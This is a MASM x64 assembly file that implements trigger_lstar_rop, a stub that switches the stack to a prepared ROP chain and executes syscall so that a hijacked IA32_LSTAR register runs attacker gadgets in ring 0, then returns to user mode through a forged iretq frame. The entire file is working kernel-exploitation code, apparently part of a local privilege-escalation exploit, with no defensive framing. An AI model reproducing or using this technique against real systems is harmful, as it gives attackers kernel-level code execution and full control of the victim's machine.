; lstar_stub.asm — MASM x64
;
; Provides trigger_lstar_rop():
;   Saves the caller's context, fills the iretq frame fields in the
;   ROP chain buffer, switches RSP to the chain, and executes `syscall`.
;   The chain runs in ring 0 (via hijacked IA32_LSTAR) and returns
;   here via iretq.
;
; Prototype:
;   extern "C" void trigger_lstar_rop(
;       void*      rop_stack,          ; rcx — new RSP (ROP chain)
;       uint64_t*  iretq_rip_slot,     ; rdx — pointer to iretq RIP in chain
;       uint64_t*  iretq_rsp_slot,     ; r8  — pointer to iretq RSP in chain
;       uint64_t*  iretq_rflags_slot   ; r9  — pointer to iretq RFLAGS in chain
;   );
;
; After `syscall` the CPU is in ring 0 with:
;   RIP = IA32_LSTAR (our gadget), RCX = return_label, R11 = RFLAGS,
;   RSP = rop_stack (unchanged by syscall itself).
; The chain pops arguments, calls the target function, optionally
; restores LSTAR via wrmsr, and returns via iretq whose frame we
; filled here.

.code

trigger_lstar_rop PROC
    ; --- Save callee-saved registers on the CURRENT stack ---
    push    rbx
    push    rbp
    push    rsi
    push    rdi
    push    r12
    push    r13
    push    r14
    push    r15
    pushfq                          ; save RFLAGS

    ; --- Fill iretq frame fields in the ROP chain ---
    lea     rax, return_from_chain  ; after-syscall instruction pointer
    mov     [rdx], rax              ; iretq RIP  = return_from_chain
    mov     [r8],  rsp              ; iretq RSP  = current RSP (after pushes)
    pushfq
    pop     rax
    mov     [r9], rax               ; iretq RFLAGS

    ; --- Switch RSP to the ROP chain and trigger ---
    mov     rsp, rcx                ; rsp = rop_stack (first chain entry)
    syscall                         ; RIP → LSTAR, ring 0, chain runs

return_from_chain:
    ; The iretq at the end of the chain lands us here with:
    ;   RSP = the saved value we stored in [r8] (after the pushes above)
    ;   Ring 3, interrupts re-enabled by restored RFLAGS

    popfq
    pop     r15
    pop     r14
    pop     r13
    pop     r12
    pop     rdi
    pop     rsi
    pop     rbp
    pop     rbx
    ret

trigger_lstar_rop ENDP

END
